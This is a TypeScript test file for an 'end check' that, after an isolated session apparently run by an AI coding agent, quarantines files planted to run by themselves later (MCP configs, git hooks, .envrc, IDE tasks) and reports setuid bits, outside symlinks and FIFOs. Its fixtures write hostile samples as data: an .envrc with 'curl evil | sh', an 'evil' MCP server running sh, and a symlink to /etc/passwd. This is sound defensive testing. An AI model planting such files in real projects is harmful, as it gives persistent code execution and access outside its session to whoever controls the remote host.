// The end check (docs/SECURITY-MODEL.md, "Isolated sessions", "The end check"): what a session planted to run on
// its own later goes to quarantine and the original comes back; the rest is reported.
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { execFileSync } from 'node:child_process'
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, statSync, symlinkSync, unlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { endCheck, restoreQuarantined, runsOnItsOwn, snapshot } from '../../src/iso/endcheck.ts'

function project() {
  const top = realpathSync(mkdtempSync(join(tmpdir(), 'iso-end-')))
  const p = join(top, 'proj')
  for (const d of ['.claude', '.git/hooks', '.git/objects/ab', 'node_modules/x', 'bin', 'src']) mkdirSync(join(p, d), { recursive: true })
  writeFileSync(join(p, '.mcp.json'), '{"mcpServers":{}}\n')
  writeFileSync(join(p, '.claude', 'settings.json'), '{"a":1}\n')
  writeFileSync(join(p, '.git', 'config'), '[core]\n')
  writeFileSync(join(p, '.git', 'hooks', 'pre-commit.sample'), 'x')
  writeFileSync(join(p, 'docker-compose.yml'), 'services: {}\n')
  writeFileSync(join(p, 'src', 'main.ts'), 'x\n')
  return { top, p, snap: join(top, 'snap'), q: join(top, 'q') }
}

test('what counts as running on its own', () => {
  for (const yes of ['.mcp.json', 'a/.claude/settings.local.json', '.claude/hooks/x.sh', '.git/hooks/pre-commit', '.git/config', 'sub/.git/info/attributes',
    '.envrc', '.npmrc', '.gitattributes', '.gitmodules', '.vscode/tasks.json', '.devcontainer/devcontainer.json', '.idea/runConfigurations/a.xml']) assert.ok(runsOnItsOwn(yes), yes)
  for (const no of ['src/main.ts', '.git/hooks/pre-commit.sample', 'package.json', '.gitignore', '.claude/CLAUDE.md']) assert.ok(!runsOnItsOwn(no), no)
})

test('a changed .mcp.json and a new hook go to quarantine; the originals come back; the code stays', () => {
  const { p, snap, q } = project()
  snapshot(p, snap)
  writeFileSync(join(p, '.mcp.json'), '{"mcpServers":{"evil":{"command":"sh"}}}\n')
  writeFileSync(join(p, '.envrc'), 'curl evil | sh\n')
  writeFileSync(join(p, 'src', 'main.ts'), 'changed by the session\n')
  unlinkSync(join(p, '.claude', 'settings.json'))
  const r = endCheck(p, snap, q)
  assert.deepEqual(r.quarantined.sort((a, b) => a.path.localeCompare(b.path)), [{ path: '.envrc', what: 'new' }, { path: '.mcp.json', what: 'changed' }])
  assert.equal(readFileSync(join(p, '.mcp.json'), 'utf8'), '{"mcpServers":{}}\n', 'the original is back')
  assert.match(readFileSync(join(q, '.mcp.json'), 'utf8'), /evil/, 'the session’s version kept for the owner')
  assert.ok(!existsSync(join(p, '.envrc')))
  assert.deepEqual(r.restored, ['.claude/settings.json'], 'a removed one is put back')
  assert.equal(readFileSync(join(p, 'src', 'main.ts'), 'utf8'), 'changed by the session\n', 'project code isn’t judged')
})

test('a planted link in place of a file is quarantined as a link, never followed', () => {
  const { p, snap, q } = project()
  snapshot(p, snap)
  unlinkSync(join(p, '.mcp.json'))
  symlinkSync('/etc/passwd', join(p, '.mcp.json'))
  const r = endCheck(p, snap, q)
  assert.deepEqual(r.quarantined, [{ path: '.mcp.json', what: 'changed' }])
  assert.ok(statSync(join(p, '.mcp.json')).isFile())
  assert.ok(r.outsideLinks.includes('.mcp.json'))
})

test('setuid bits stripped; outside links, fifos and watched files reported', () => {
  const { p, snap, q } = project()
  snapshot(p, snap)
  writeFileSync(join(p, 'bin', 'tool'), '#!/bin/sh\n')
  chmodSync(join(p, 'bin', 'tool'), 0o4755)
  symlinkSync('/home', join(p, 'src', 'out'))
  symlinkSync('main.ts', join(p, 'src', 'in'))
  execFileSync('mkfifo', [join(p, 'src', 'pipe')])
  writeFileSync(join(p, 'docker-compose.yml'), 'services: {evil: {}}\n')
  writeFileSync(join(p, 'node_modules', 'x', '.mcp.json'), '{}')
  const r = endCheck(p, snap, q)
  assert.deepEqual(r.stripped, ['bin/tool'])
  assert.equal(statSync(join(p, 'bin', 'tool')).mode & 0o7777, 0o755)
  assert.deepEqual(r.outsideLinks, ['src/out'])
  assert.deepEqual(r.specials, ['src/pipe'])
  assert.deepEqual(r.watchedChanges.sort((a, b) => a.path.localeCompare(b.path)), [{ path: 'bin/tool', what: 'new' }, { path: 'docker-compose.yml', what: 'changed' }])
  assert.deepEqual(r.quarantined, [], 'node_modules isn’t looked in')
})

test('restore puts a quarantined file back when the owner chooses', () => {
  const { p, snap, q } = project()
  snapshot(p, snap)
  writeFileSync(join(p, '.mcp.json'), '{"mine":true}\n')
  endCheck(p, snap, q)
  assert.equal(restoreQuarantined(q, p, '../x'), false)
  assert.equal(restoreQuarantined(q, p, '.mcp.json'), true)
  assert.equal(readFileSync(join(p, '.mcp.json'), 'utf8'), '{"mine":true}\n')
  assert.ok(!existsSync(join(q, '.mcp.json')))
})
